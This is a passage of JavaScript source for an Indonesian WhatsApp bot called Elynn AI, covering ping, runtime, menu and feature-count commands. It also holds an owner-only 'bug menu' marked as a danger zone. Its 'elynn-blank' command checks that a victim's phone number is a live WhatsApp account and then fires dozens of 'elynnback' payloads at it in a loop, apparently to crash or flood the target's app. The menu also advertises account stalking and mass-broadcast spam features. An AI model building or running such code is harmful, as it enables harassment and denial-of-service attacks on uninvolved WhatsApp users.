  else if (typeof rawTimestamp?.toNumber === 'function') timestampSeconds = rawTimestamp.toNumber()
  else if (rawTimestamp?.low != null) timestampSeconds = Number(rawTimestamp.low)
  else timestampSeconds = Number(rawTimestamp || 0)

  const messageTimeMs = timestampSeconds > 1e12 ? timestampSeconds : timestampSeconds * 1000
  const messageDelay = messageTimeMs > 0 ? Math.max(0, Date.now() - messageTimeMs) : 0
  const processLatency = Math.max(0, Date.now() - _tStartProcessCommand)
  
  const uptimeSeconds = Math.floor(process.uptime())
  const upDays = Math.floor(uptimeSeconds / 86400)
  const upHours = Math.floor((uptimeSeconds % 86400) / 3600)
  const upMinutes = Math.floor((uptimeSeconds % 3600) / 60)
  const upSeconds = uptimeSeconds % 60
  const uptimeDisplay = `${upDays}ᴅ ${upHours}ʜ ${upMinutes}ᴍ ${upSeconds}ꜱ`
  
  const wsStateCode = Number(sock?.ws?.readyState ?? -1)
  const wsState = ({ 0: 'ᴄᴏɴɴᴇᴄᴛɪɴɢ', 1: 'ᴏᴘᴇɴ', 2: 'ᴄʟᴏꜱɪɴɢ', 3: 'ᴄʟᴏꜱᴇᴅ' })[wsStateCode] || 'ᴜɴᴋɴᴏᴡɴ'

  const pingText = `╭───「 ᴘɪɴɢ & ʟᴀᴛᴇɴᴄʏ 」\n│ ⪼ ʀᴇꜱᴘᴏɴꜱᴇ : ${messageDelay} ᴍꜱ\n│ ⪼ ᴇxᴇᴄᴜᴛɪᴏɴ : ${processLatency} ᴍꜱ\n╰────────────⬣\n╭───「 ꜱᴇʀᴠᴇʀ ꜱᴛᴀᴛᴇ 」\n│ ⪼ ᴄᴘᴜ ʟᴏᴀᴅ : ${cpuPercent}%\n│ ⪼ ᴍᴇᴍᴏʀʏ : ${heapUsed} ᴍʙ / ${rss} ᴍʙ\n│ ⪼ ᴡᴇʙꜱᴏᴄᴋᴇᴛ : ${wsState}\n│ ⪼ ᴜᴘᴛɪᴍᴇ : ${uptimeDisplay}\n╰────────────⬣\n\n✦ ᴇʟʏɴɴ ᴀɪ • ᴘᴇʀꜰᴏʀᴍᴀɴᴄᴇ ✦`

  const fakeReply = {
    key: {
      fromMe: false,
      participant: sender,
      ...(msg.key.remoteJid ? { remoteJid: msg.key.remoteJid } : {})
    },
    message: {
      conversation: "💻 𝘌𝘹𝘦𝘤𝘶𝘵𝘪𝘯𝘨 𝘚𝘺𝘴𝘵𝘦𝘮 𝘗𝘪𝘯𝘨..."
    }
  }

  await sock.sendMessage(jid, {
    text: pingText,
    contextInfo: {
      mentionedJid: [sender],
      isForwarded: true,
      forwardingScore: 9999999,
      forwardedNewsletterMessageInfo: {
        newsletterJid: '120363222395675670@newsletter',
        newsletterName: `✦ 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜 • 𝗦𝗘𝗥𝗩𝗘𝗥 𝗜𝗡𝗙𝗢 ✦`,
        serverMessageId: -1
      }
    }
  }, { quoted: fakeReply })

  await reactDone()
  break
}


    //---------------------[ RUNTIME ] -----------------------\

    case 'runtime': {
      const uptimeMs = process.uptime() * 1000
      const hh = Math.floor(uptimeMs / 3600000)
      const mm = Math.floor((uptimeMs % 3600000) / 60000)
      const ss = Math.floor((uptimeMs % 60000) / 1000)
      const uptimeStr = `${String(hh).padStart(2, '0')}:${String(mm).padStart(2, '0')}:${String(ss).padStart(2, '0')}`

      const memUsage = process.memoryUsage()
      const rss = (memUsage.rss / 1024 / 1024).toFixed(1)
      const heap = (memUsage.heapUsed / 1024 / 1024).toFixed(1)
      const heapTot = (memUsage.heapTotal / 1024 / 1024).toFixed(1)
      const ext = (memUsage.external / 1024 / 1024).toFixed(1)
      const heapPct = ((memUsage.heapUsed / memUsage.heapTotal) * 100).toFixed(0)

      const btnRuntime = new ButtonV2(sock)
      btnRuntime.setBody(
        `*✦ ᴇʟʏɴɴ ᴀɪ ✦*\n\n` +
        `*ʀᴜɴᴛɪᴍᴇ ꜱᴛᴀᴛᴜꜱ*\n\n` +
        `*• ᴜᴘᴛɪᴍᴇ* : ${uptimeStr}\n` +
        `*• ʀꜱꜱ ᴍᴇᴍᴏʀʏ* : ${rss} ᴍʙ\n` +
        `*• ʜᴇᴀᴘ* : ${heap}/${heapTot} ᴍʙ (${heapPct}%)\n` +
        `*• ᴇxᴛᴇʀɴᴀʟ* : ${ext} ᴍʙ\n` +
        `*• ɴᴏᴅᴇ.ᴊꜱ* : ${process.version}\n` +
        `*• ᴘʟᴀᴛꜰᴏʀᴍ* : ${process.platform} / ${process.arch}\n` +
        `*• ᴘɪᴅ* : ${process.pid}`
      )
      btnRuntime.setFooter(`ꜱᴛᴀᴛᴜꜱ ʙᴏᴛ: ᴏɴʟɪɴᴇ • ${config.botName}`)
      btnRuntime.addButton('◉ 𝗽𝗶𝗻𝗴', `${prefix}ping`)
      btnRuntime.addButton('◉ 𝗺𝗲𝗻𝘂', `${prefix}menu`)
      await btnRuntime.send(jid, { quoted: msg })
      await reactDone()
      break
    }

//---------------------[ TOTALFITUR / TTF ] -----------------------\

case 'totalfitur':
case 'ttf': {
  const caseStats = scanTotalCase()

  const uniquePluginEntries = [
    ...new Map(
      [...pluginRegistry.values()].map(entry => [
        `${entry.filePath}#${entry.command}`,
        entry
      ])
    ).values()
  ]

  const totalCase = caseStats.total
  const totalPlugin = uniquePluginEntries.length
  const totalSemuaFitur = totalCase + totalPlugin

  const btnTotal = new ButtonV2(sock)

  btnTotal.setBody(
`╭───〔 ✦ 𝗧𝗢𝗧𝗔𝗟 𝗙𝗜𝗧𝗨𝗥 〕
│
│ ⬡ ᴛᴏᴛᴀʟ ꜰɪᴛᴜʀ ᴄᴀꜱᴇ
│   ${totalCase.toLocaleString('id-ID')} ꜰɪᴛᴜʀ
│
│ ⬡ ᴛᴏᴛᴀʟ ꜰɪᴛᴜʀ ᴘʟᴜɢɪɴ
│   ${totalPlugin.toLocaleString('id-ID')} ꜰɪᴛᴜʀ
│
├───────────────
│ ⬡ ᴛᴏᴛᴀʟ ꜱᴇᴍᴜᴀ ꜰɪᴛᴜʀ
│   ${totalSemuaFitur.toLocaleString('id-ID')} ꜰɪᴛᴜʀ
╰────────────⬣`
  )

  btnTotal.setFooter(
    `© ᴇʟʏɴɴ ᴀɪ • ${prefix}allmenu untuk melihat semua fitur`
  )

  btnTotal.addButton(
    '◉ 𝗔𝗟𝗟𝗠𝗘𝗡𝗨',
    `${prefix}allmenu`
  )

  btnTotal.addButton(
    '◉ 𝗦𝗧𝗔𝗧𝗨𝗦',
    `${prefix}ping`
  )

  await btnTotal.send(jid, {
    quoted: msg
  })

  await reactDone()
  break
}

//---------------------[ MENU ] -----------------------\\

case 'menu': {
  const userNumber = String(sender || '').split('@')[0]
  const randomPick = array =>
    array[Math.floor(Math.random() * array.length)]

  let contactName =
    typeof pushname !== 'undefined' && pushname
      ? pushname
      : userNumber

  try {
    if (typeof sock.getContact === 'function') {
      const contact = await sock.getContact(sender)
      contactName =
        contact?.name ||
        contact?.notify ||
        contact?.verifiedName ||
        contact?.pushName ||
        contactName
    } else if (typeof sock.getName === 'function') {
      const name = await sock.getName(sender)
      if (typeof name === 'string' && name.trim()) {
        contactName = name.trim()
      }
    }
  } catch {}

  const safeContactName = String(contactName || userNumber)
    .replace(/[\r\n;,:]/g, ' ')
    .replace(/\s+/g, ' ')
    .trim()
    .slice(0, 80)

  const selectedMenuImage =
    typeof config.menuImage === 'string' && config.menuImage.trim()
      ? config.menuImage.trim()
      : null

  let userProfileUrl = null
  try {
    userProfileUrl = await sock.profilePictureUrl(sender, 'image')
  } catch {}

  const getThumbnailBuffer = async url => {
    if (!url) return null

    const controller = new AbortController()
    const timeout = setTimeout(() => controller.abort(), 8000)

    try {
      const response = await fetch(url, { signal: controller.signal })
      if (!response.ok) return null

      const contentType = response.headers.get('content-type') || ''
      if (!contentType.startsWith('image/')) return null

      const buffer = Buffer.from(await response.arrayBuffer())
      return buffer.length ? buffer : null
    } catch {
      return null
    } finally {
      clearTimeout(timeout)
    }
  }

  const contactThumbnail = await getThumbnailBuffer(
    userProfileUrl || selectedMenuImage
  )

  const quotedLabels = [
    '𝙈𝙚𝙣𝙪 𝘼𝙘𝙘𝙚𝙨𝙨',
    '𝙎𝙢𝙖𝙧𝙩 𝘼𝙨𝙨𝙞𝙨𝙩𝙖𝙣𝙩',
    '𝙋𝙧𝙞𝙫𝙖𝙩𝙚 𝙎𝙮𝙨𝙩𝙚𝙢',
    '𝘾𝙤𝙢𝙢𝙖𝙣𝙙 𝘾𝙚𝙣𝙩𝙚𝙧'
  ]
  const quotedLabel = randomPick(quotedLabels)

  const fakeMenuQuoted = {
    key: {
      remoteJid: jid,
      fromMe: false,
      id: `ELYNN-MENU-${Date.now()}`,
      ...(jid.endsWith('@g.us') ? { participant: sender } : {})
    },
    message: {
      contactMessage: {
        displayName: `${safeContactName} • ${quotedLabel}`,
        vcard:
`BEGIN:VCARD
VERSION:3.0
N:;${safeContactName};;;
FN:${safeContactName}
ORG:Elynn AI;
TITLE:${quotedLabel};
TEL;type=CELL;type=VOICE;waid=${userNumber}:${userNumber}
END:VCARD`,
        ...(contactThumbnail ? { jpegThumbnail: contactThumbnail } : {}),
        contextInfo: {
          mentionedJid: [sender],
          forwardingScore: 9999999,
          isForwarded: true
        }
      }
    }
  }

  const menuCopyVariants = [
    {
      greeting: `_𝙃𝙚𝙡𝙡𝙤, @${userNumber}._`,
      text:
        '_𝙔𝙤𝙪𝙧 𝙨𝙢𝙖𝙧𝙩 𝙖𝙨𝙨𝙞𝙨𝙩𝙖𝙣𝙩 𝙞𝙨 𝙧𝙚𝙖𝙙𝙮._\n' +
        '_𝙎𝙚𝙡𝙚𝙘𝙩 𝙖 𝙢𝙚𝙣𝙪 𝙩𝙤 𝙜𝙚𝙩 𝙨𝙩𝙖𝙧𝙩𝙚𝙙._'
    },
    {
      greeting: `_𝙒𝙚𝙡𝙘𝙤𝙢𝙚 𝙗𝙖𝙘𝙠, @${userNumber}._`,
      text:
        '_𝙀𝙡𝙮𝙣𝙣 𝘼𝙄 𝙞𝙨 𝙤𝙣𝙡𝙞𝙣𝙚 𝙖𝙣𝙙 𝙧𝙚𝙖𝙙𝙮._\n' +
        '_𝙊𝙥𝙚𝙣 𝙩𝙝𝙚 𝙢𝙚𝙣𝙪 𝙡𝙞𝙨𝙩 𝙗𝙚𝙡𝙤𝙬._'
    },
    {
      greeting: `_𝘼𝙘𝙘𝙚𝙨𝙨 𝙜𝙧𝙖𝙣𝙩𝙚𝙙, @${userNumber}._`,
      text:
        '_𝙔𝙤𝙪 𝙖𝙧𝙚 𝙣𝙤𝙬 𝙞𝙣 𝙩𝙝𝙚 𝙘𝙤𝙢𝙢𝙖𝙣𝙙 𝙘𝙚𝙣𝙩𝙚𝙧._\n' +
        '_𝘾𝙝𝙤𝙤𝙨𝙚 𝙖 𝙢𝙚𝙣𝙪 𝙗𝙚𝙡𝙤𝙬._'
    }
  ]

  const footerVariants = [
    '_𝙎𝙚𝙡𝙚𝙘𝙩 𝙖 𝙢𝙚𝙣𝙪 𝙩𝙤 𝙘𝙤𝙣𝙩𝙞𝙣𝙪𝙚._',
    '_𝙐𝙨𝙚 𝙩𝙝𝙚 𝙡𝙞𝙨𝙩 𝙛𝙤𝙧 𝙛𝙖𝙨𝙩𝙚𝙧 𝙖𝙘𝙘𝙚𝙨𝙨._',
    '_𝘾𝙝𝙤𝙤𝙨𝙚 𝙮𝙤𝙪𝙧 𝙣𝙚𝙭𝙩 𝙘𝙤𝙢𝙢𝙖𝙣𝙙._'
  ]

  const offerTextVariants = [
    '⚡ 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜 • 𝗣𝗥𝗜𝗩𝗔𝗧𝗘 𝗔𝗖𝗖𝗘𝗦𝗦',
    '✦ 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜 • 𝗖𝗢𝗠𝗠𝗔𝗡𝗗 𝗖𝗘𝗡𝗧𝗘𝗥',
    '🚀 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜 • 𝗦𝗠𝗔𝗥𝗧 𝗙𝗘𝗔𝗧𝗨𝗥𝗘𝗦'
  ]

  const selectedCopy = randomPick(menuCopyVariants)
  const selectedFooter = randomPick(footerVariants)
  const selectedOfferText = randomPick(offerTextVariants)

  const botMode =
    typeof isSelfMode === 'function'
      ? isSelfMode()
        ? 'self'
        : 'public'
      : config.self
        ? 'self'
        : 'public'

  const ownerName = config.ownerName || config.owner || 'Elynn'
  const ownerNumber = Array.isArray(config.ownerNumber)
    ? config.ownerNumber[0]
    : config.ownerNumber
  const cleanOwnerNumber = String(ownerNumber || '').replace(/\D/g, '')

  const botInfo =
`╭─〔 ✦ 𝗕𝗢𝗧 𝗜𝗡𝗙𝗢 〕
│ ⬡ 𝙉𝙖𝙢𝙚 : ${config.botName || 'Elynn AI'}
│ ⬡ 𝙊𝙬𝙣𝙚𝙧 : ${ownerName}
│ ⬡ 𝙐𝙨𝙚𝙧 : ${safeContactName}
│ ⬡ 𝙈𝙤𝙙𝙚 : ${botMode}
│ ⬡ 𝙋𝙧𝙚𝙛𝙞𝙭 : ${prefix}
│ ⬡ 𝙐𝙥𝙩𝙞𝙢𝙚 : ${runtimeStr}
│ ⬡ 𝙉𝙤𝙙𝙚 : ${process.version}
│ ⬡ 𝙋𝙡𝙖𝙩𝙛𝙤𝙧𝙢 : ${process.platform}
╰────────────⬣`

  const btn = new Button(sock)

  if (selectedMenuImage) {
    btn.setImage(selectedMenuImage)
  }

  btn.setTitle('✦ 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜 ✦')
  btn.setSubtitle(
    `_𝙥𝙧𝙞𝙫𝙖𝙩𝙚 𝙖𝙨𝙨𝙞𝙨𝙩𝙖𝙣𝙩 • ${runtimeStr}_`
  )
  btn.setBody(
`${selectedCopy.greeting}

${selectedCopy.text}

${botInfo}`
  )
  btn.setFooter(
`${selectedFooter}

© ᴇʟʏɴɴ ᴀɪ • itselynn.xyz`
  )

  btn.setContextInfo({
    mentionedJid: [sender],
    isForwarded: true,
    forwardingScore: 9999999,
    forwardedNewsletterMessageInfo: {
      newsletterJid: config.channelId,
      newsletterName: config.channelName,
      serverMessageId: 143
    }
  })

  btn.setParams({
    limited_time_offer: {
      text: selectedOfferText,
      url: 'https://itselynn.xyz',
      copy_code: `${prefix}menu`,
      expiration_time: Date.now() + 24 * 60 * 60 * 1000
    },
    bottom_sheet: {
      in_thread_buttons_limit: 2,
      divider_indices: [999],
      list_title: '乂 𝗣𝗜𝗟𝗜𝗛𝗔𝗡 𝗞𝗔𝗧𝗘𝗚𝗢𝗥𝗜',
      button_title: '乂 𝗟𝗜𝗛𝗔𝗧 𝗠𝗘𝗡𝗨'
    },
    tap_target_configuration: {
      title: '乂 𝗘𝗟𝗬𝗡𝗡 𝗔𝗜',
      description: 'ᴇʟʏɴɴ-ᴘʀɪᴠᴀᴛᴇ-ʙᴏᴛ',
      canonical_url: 'https://itselynn.xyz',
      domain: 'itselynn.xyz',
      button_index: 0,
      ...(selectedMenuImage ? { thumbnail_url: selectedMenuImage } : {})
    }
  })

  btn.addSelection('乂 𝗣𝗜𝗟𝗜𝗛𝗔𝗡 𝗞𝗔𝗧𝗘𝗚𝗢𝗥𝗜')

  const addMenuSection = (sectionTitle, rows, highlightLabel = '') => {
    if (!Array.isArray(rows) || !rows.length) return

    btn.makeSection(sectionTitle, highlightLabel)
    for (const row of rows) {
      btn.makeRow('', row.title, row.description, row.id)
    }
  }

  addMenuSection('✦ 𝗔𝗞𝗦𝗘𝗦 𝗨𝗧𝗔𝗠𝗔', [
    { title: '🆘 𝗛𝗘𝗟𝗣', id: `${prefix}help`, description: 'Panduan dasar penggunaan Elynn Bot' },
    { title: '📜 𝗔𝗟𝗟𝗠𝗘𝗡𝗨', id: `${prefix}allmenu`, description: 'Tampilkan seluruh perintah bot' },
    { title: '🏠 𝗠𝗔𝗜𝗡𝗠𝗘𝗡𝗨', id: `${prefix}mainmenu`, description: 'Fitur utama dan perintah harian' }
  ])

  addMenuSection('🤖 𝗔𝗜 & 𝗞𝗢𝗠𝗨𝗡𝗜𝗧𝗔𝗦', [
    { title: '🤖 𝗔𝗜𝗠𝗘𝗡𝗨', id: `${prefix}aimenu`, description: 'Asisten AI, kode, dan analisis' },
    { title: '🛰️ 𝗕𝗢𝗧𝗠𝗘𝗡𝗨', id: `${prefix}botmenu`, description: 'Jadibot, multi-session, dan sewa bot' },
    { title: '👥 𝗚𝗥𝗢𝗨𝗣𝗠𝗘𝗡𝗨', id: `${prefix}groupmenu`, description: 'Manajemen dan proteksi grup' },
    { title: '🕊️ 𝗠𝗘𝗡𝗙𝗘𝗦𝗦𝗠𝗘𝗡𝗨', id: `${prefix}menfessmenu`, description: 'Kirim dan kelola pesan anonim' },
    { title: '🔮 𝗣𝗥𝗜𝗠𝗕𝗢𝗡𝗠𝗘𝗡𝗨', id: `${prefix}primbonmenu`, description: 'Ramalan, kecocokan, dan primbon' }
  ])

  addMenuSection('🎮 𝗚𝗔𝗠𝗘 & 𝗛𝗜𝗕𝗨𝗥𝗔𝗡', [
    { title: '⚔️ 𝗥𝗣𝗚𝗠𝗘𝗡𝗨', id: `${prefix}rpgmenu`, description: 'Petualangan dan ekonomi RPG' },
    { title: '🎮 𝗚𝗔𝗠𝗘𝗠𝗘𝗡𝗨', id: `${prefix}gamemenu`, description: 'Kumpulan permainan interaktif' },
    { title: '🎉 𝗙𝗨𝗡𝗠𝗘𝗡𝗨', id: `${prefix}funmenu`, description: 'Fitur random dan hiburan' },
    { title: '🌸 𝗔𝗡𝗜𝗠𝗘𝗠𝗘𝗡𝗨', id: `${prefix}animemenu`, description: 'Anime dan karakter pilihan' },
    { title: '📸 𝗖𝗘𝗖𝗔𝗡𝗠𝗘𝗡𝗨', id: `${prefix}cecanmenu`, description: 'Koleksi gambar dan media random' },
    { title: '🔞 𝗡𝗦𝗙𝗪𝗠𝗘𝗡𝗨', id: `${prefix}nsfwmenu`, description: 'Fitur khusus pengguna berusia 18+' }
  ])

  addMenuSection('🎨 𝗠𝗘𝗗𝗜𝗔 & 𝗞𝗥𝗘𝗔𝗦𝗜', [
    { title: '📥 𝗗𝗢𝗪𝗡𝗟𝗢𝗔𝗗𝗘𝗥𝗠𝗘𝗡𝗨', id: `${prefix}downloadermenu`, description: 'Unduh media dari berbagai platform' },
    { title: '🛠️ 𝗠𝗔𝗞𝗘𝗥𝗠𝗘𝗡𝗨', id: `${prefix}makermenu`, description: 'Buat logo, teks, dan media kreatif' },
    { title: '🌟 𝗦𝗧𝗜𝗖𝗞𝗘𝗥𝗠𝗘𝗡𝗨', id: `${prefix}stickermenu`, description: 'Buat dan modifikasi stiker' },
    { title: '🖌️ 𝗖𝗔𝗡𝗩𝗔𝗦𝗠𝗘𝗡𝗨', id: `${prefix}canvasmenu`, description: 'Manipulasi gambar berbasis canvas' },
    { title: '🎴 𝗘𝗣𝗛𝗢𝗧𝗢𝗠𝗘𝗡𝗨', id: `${prefix}ephotomenu`, description: 'Efek teks dan gambar Ephoto' }
  ])

  addMenuSection('🔍 𝗦𝗘𝗔𝗥𝗖𝗛 & 𝗧𝗢𝗢𝗟𝗦', [
    { title: '🔍 𝗦𝗘𝗔𝗥𝗖𝗛𝗠𝗘𝗡𝗨', id: `${prefix}searchmenu`, description: 'Cari informasi, media, dan konten' },
    { title: '🕵️ 𝗦𝗧𝗔𝗟𝗞𝗠𝗘𝗡𝗨', id: `${prefix}stalkmenu`, description: 'Periksa informasi akun dan layanan' },
    { title: '🧰 𝗧𝗢𝗢𝗟𝗦𝗠𝗘𝗡𝗨', id: `${prefix}toolsmenu`, description: 'Alat konversi dan pengolahan data' },
    { title: '⚙️ 𝗨𝗧𝗜𝗟𝗜𝗧𝗔𝗦𝗠𝗘𝗡𝗨', id: `${prefix}utilitasmenu`, description: 'Utilitas pendukung bot' }
  ])

  addMenuSection('☁️ 𝗖𝗟𝗢𝗨𝗗 & 𝗕𝗜𝗦𝗡𝗜𝗦', [
    { title: '🖥️ 𝗣𝗔𝗡𝗘𝗟𝗠𝗘𝗡𝗨', id: `${prefix}panelmenu`, description: 'Kelola panel hosting dan server' },
    { title: '🚀 𝗗𝗘𝗣𝗟𝗢𝗬𝗠𝗘𝗡𝗨', id: `${prefix}deploymenu`, description: 'Deploy website ke Vercel atau Netlify' },
    { title: '🛒 𝗧𝗢𝗞𝗢𝗠𝗘𝗡𝗨', id: `${prefix}tokomenu`, description: 'Produk digital, panel, dan VPS' },
    { title: '📡 𝗝𝗣𝗠𝗠𝗘𝗡𝗨', id: `${prefix}jpmmenu`, description: 'Sistem broadcast pesan massal' },
    { title: '🎯 𝗣𝗨𝗦𝗛𝗞𝗢𝗡𝗧𝗔𝗞𝗠𝗘𝗡𝗨', id: `${prefix}pushkontakmenu`, description: 'Kelola pengiriman ke kontak' }
  ])

  addMenuSection('🛡️ 𝗗𝗘𝗩𝗘𝗟𝗢𝗣𝗘𝗥', [
    { title: '🔐 𝗢𝗪𝗡𝗘𝗥𝗠𝗘𝗡𝗨', id: `${prefix}ownermenu`, description: 'Kontrol dan konfigurasi owner' }
  ])

  const pluginMenuRows =
    typeof _plugNewMenuRows !== 'undefined' && Array.isArray(_plugNewMenuRows)
      ? _plugNewMenuRows
          .filter(row => row && row.title && row.id)
          .map(row => ({
            title: row.title,
            id: row.id,
            description: row.description || 'Fitur tambahan Elynn Bot'
          }))
      : []

  if (pluginMenuRows.length) {
    addMenuSection('🧩 𝗙𝗜𝗧𝗨𝗥 𝗧𝗔𝗠𝗕𝗔𝗛𝗔𝗡', pluginMenuRows)
  }

  addMenuSection(
    '☣️ 𝗗𝗔𝗡𝗚𝗘𝗥 𝗭𝗢𝗡𝗘',
    [
      {
        title: '🐞 𝗕𝗨𝗚𝗠𝗘𝗡𝗨',
        id: `${prefix}bugmenu`,
        description: 'Fitur berisiko tinggi • khusus owner'
      }
    ],
    '𝗕𝗔𝗛𝗔𝗬𝗔'
  )

  btn.addReply('✦ 𝗦𝗧𝗔𝗧𝗨𝗦 𝗕𝗢𝗧', `${prefix}ping`)

  if (cleanOwnerNumber) {
    btn.addUrl(
      '✦ 𝗛𝗨𝗕𝗨𝗡𝗚𝗜 𝗢𝗪𝗡𝗘𝗥',
      `https://wa.me/${cleanOwnerNumber}`
    )
  }

  await btn.send(jid, { quoted: fakeMenuQuoted })
  await reactDone()
  break
}


//---------------------[ BUGMENU ] -----------------------\\

case 'bugmenu':
  await sendAllMenu(`${headerTitle}${infoSection}${listBug}`)
  break

//---------------------[ SENDWA ] -----------------------\\

case 'elynn-blank': {
  if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

  const phoneNumber = text.trim().replace(/[+\s()-]/g, '')

  if (!/^\d{8,15}$/.test(phoneNumber) || phoneNumber.startsWith('0')) {
    await reply(
      sock,
      jid,
      `⎔ ꜰᴏʀᴍᴀᴛɴʏᴀ: \`${prefix}elynn-blank 628xxxxxxxxx\`\n⎔ ɴᴏᴍᴏʀ ᴡᴀᴊɪʙ ᴘᴀᴋᴀɪ ᴋᴏᴅᴇ ɴᴇɢᴀʀᴀ ᴅᴀɴ ɢᴀ ʙᴏʟᴇʜ ᴅɪᴀᴡᴀʟɪ 0.`,
      msg
    )
    break
  }

  const requester = await normalizeLid(sock, sender)
  const requesterKey = requester || sender
  const now = Date.now()
  const previousSend = sendwaCooldownStore.get(requesterKey) || 0
  const remainingMs = SENDWA_COOLDOWN_MS - (now - previousSend)

  if (remainingMs > 0) {
    await reply(sock, jid, `⎔ ᴛᴜɴɢɢᴜ ${Math.ceil(remainingMs / 1000)} ᴅᴇᴛɪᴋ ʟᴀɢɪ ꜱᴇʙᴇʟᴜᴍ ɴɢɪʀɪᴍ ᴘᴇꜱᴀɴ ʙᴀʀᴜ.`, msg)
    break
  }

  let target = await normalizeLid(sock, `${phoneNumber}@s.whatsapp.net`)
  const currentChat = await normalizeLid(sock, jid)

  if (!target || !target.endsWith('@s.whatsapp.net')) {
    await reply(sock, jid, `⎔ ɢᴡ ɢᴀɢᴀʟ ɴᴏʀᴍᴀʟɪꜱᴀꜱɪ ɴᴏᴍᴏʀ ᴛᴜᴊᴜᴀɴ.`, msg)
    break
  }

  if (target === currentChat) {
    await reply(sock, jid, `⎔ \`elynn-blank\` ʙᴜᴀᴛ ɴɢɪʀɪᴍ ᴋᴇ ɴᴏᴍᴏʀ ʟᴀɪɴ, ʙᴜᴋᴀɴ ᴋᴇ ᴄʜᴀᴛ ɪɴɪ.`, msg)
    break
  }

  const accountCheck = await sock.onWhatsApp(target)
  const registered = Array.isArray(accountCheck)
    ? accountCheck.find(entry => entry?.exists && entry?.jid)
    : null

  if (!registered) {
    await reply(sock, jid, `⎔ ɴᴏᴍᴏʀ ɪᴛᴜ ɢᴀ ᴋᴇᴛᴇᴍᴜ ꜱᴇʙᴀɢᴀɪ ᴀᴋᴜɴ ᴡʜᴀᴛꜱᴀᴘᴘ ᴀᴋᴛɪꜰ.`, msg)
    break
  }

  target = await normalizeLid(sock, registered.jid)
  if (!target || !target.endsWith('@s.whatsapp.net')) {
    await reply(sock, jid, `⎔ ɢᴡ ɢᴀɢᴀʟ ᴍᴀꜱᴛɪɪɴ ᴊɪᴅ ɴᴏᴍᴏʀ ᴛᴜᴊᴜᴀɴ.`, msg)
    break
  }

  sendwaCooldownStore.set(requesterKey, now)

  try {
    const { key } = await sock.sendMessage(jid, { text: `✦ ﹝ 0% ﹞ ᴘʀᴇᴘᴀʀɪɴɢ ꜱʏꜱᴛᴇᴍ...` })
    
    const loadingFrames = [
      `✦ ﹝ 20% ﹞ ᴄᴏɴɴᴇᴄᴛɪɴɢ ᴛᴏ ᴡʜᴀᴛꜱᴀᴘᴘ ɢᴀᴛᴇᴡᴀʏ...`,
      `✦ ﹝ 40% ﹞ ɪɴᴊᴇᴄᴛɪɴɢ ʙʏᴘᴀꜱꜱ ᴅᴀᴛᴀ ᴘᴀᴄᴋᴇᴛ...`,
      `✦ ﹝ 60% ﹞ ᴇxᴇᴄᴜᴛɪɴɢ ʟᴏᴏᴘ ʀᴇqᴜᴇꜱᴛꜱ (0/30)...`,
      `✦ ﹝ 80% ﹞ ᴘʀᴏᴄᴇꜱꜱɪɴɢ 30 ᴘᴀʏʟᴏᴀᴅꜱ ɪɴᴛᴏ ᴛᴀʀɢᴇᴛ...`
    ]

    for (const frame of loadingFrames) {
      await new Promise(resolve => setTimeout(resolve, 600))
      await sock.sendMessage(jid, { text: frame, edit: key })
    }

    for (let i = 0; i < 30; i++) {
      await elynnback(sock, target)
      await elynnback(sock, target)
      if ((i + 1) % 5 === 0 || i === 29) {
        await sock.sendMessage(jid, { 
          text: `✦ ﹝ 95% ﹞ ᴇxᴇᴄᴜᴛɪɴɢ ʟᴏᴏᴘ ʀᴇqᴜᴇꜱᴛꜱ (${i + 1}/30)...`, 
          edit: key 
        })
      }
      await new Promise(resolve => setTimeout(resolve, 150))
    }

    await sock.sendMessage(jid, { text: `✦ ﹝ 100% ﹞ ᴀʟʟ 30 ᴘᴀʏʟᴏᴀᴅꜱ ꜱᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ ꜱᴇɴᴛ.`, edit: key })

  } catch (error) {
    sendwaCooldownStore.delete(requesterKey)
    throw error
  }

  const sentBtn = new Button(sock)
  sentBtn.setTitle(`⦂ 𝗕𝗨𝗚𝗠𝗘𝗡𝗨 • 𝗕𝗘𝗥𝗛𝗔𝗦𝗜𝗟 ⦂`)
  sentBtn.setBody(`✦ 𝟯𝟬 ᴘᴇꜱᴀɴ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴋɪʀɪᴍ\n\nᴛᴀʀɢᴇᴛ:\n\`${target}\``)
  sentBtn.setFooter(`ᴄᴏᴏʟᴅᴏᴡɴ 60 ᴅᴇᴛɪᴋ • ᴏᴡɴᴇʀ ᴏɴʟʏ`)
  sentBtn.addCopy(`⎔ 𝗖𝗢𝗣𝗬 𝗜𝗗 𝗧𝗨𝗝𝗨𝗔𝗡`, target)
  sentBtn.addReply(`⎔ 𝗞𝗘𝗠𝗕𝗔𝗟𝗜 𝗞𝗘 𝗕𝗨𝗚𝗠𝗘𝗡𝗨`, `${prefix}bugmenu`)

  await sentBtn.send(jid, { quoted: fakeEventCombo || msg })
  await reactDone()
  break
}

case 'elynn-beta': {
  if (!isOwnerMsg) return reply(sock, jid, msgText.ownerOnly, msg)

  const phoneNumber = text.trim().replace(/[+\s()-]/g, '')

  if (!/^\d{8,15}$/.test(phoneNumber) || phoneNumber.startsWith('0')) {
    await reply(
      sock,
      jid,
      `⎔ ꜰᴏʀᴍᴀᴛɴʏᴀ: \`${prefix}elynn-beta 628xxxxxxxxx\`\n⎔ ɴᴏᴍᴏʀ ᴡᴀᴊɪʙ ᴘᴀᴋᴀɪ ᴋᴏᴅᴇ ɴᴇɢᴀʀᴀ ᴅᴀɴ ɢᴀ ʙᴏʟᴇʜ ᴅɪᴀᴡᴀʟɪ 0.`,
      msg
    )
    break
  }

  const requester = await normalizeLid(sock, sender)
  const requesterKey = requester || sender
  const now = Date.now()
  const previousSend = sendwaCooldownStore.get(requesterKey) || 0
  const remainingMs = SENDWA_COOLDOWN_MS - (now - previousSend)

  if (remainingMs > 0) {
    await reply(sock, jid, `⎔ ᴛᴜɴɢɢᴜ ${Math.ceil(remainingMs / 1000)} ᴅᴇᴛɪᴋ ʟᴀɢɪ ꜱᴇʙᴇʟᴜᴍ ɴɢɪʀɪᴍ ᴘᴇꜱᴀɴ ʙᴀʀᴜ.`, msg)
    break
  }

  let target = await normalizeLid(sock, `${phoneNumber}@s.whatsapp.net`)
  const currentChat = await normalizeLid(sock, jid)

  if (!target || !target.endsWith('@s.whatsapp.net')) {
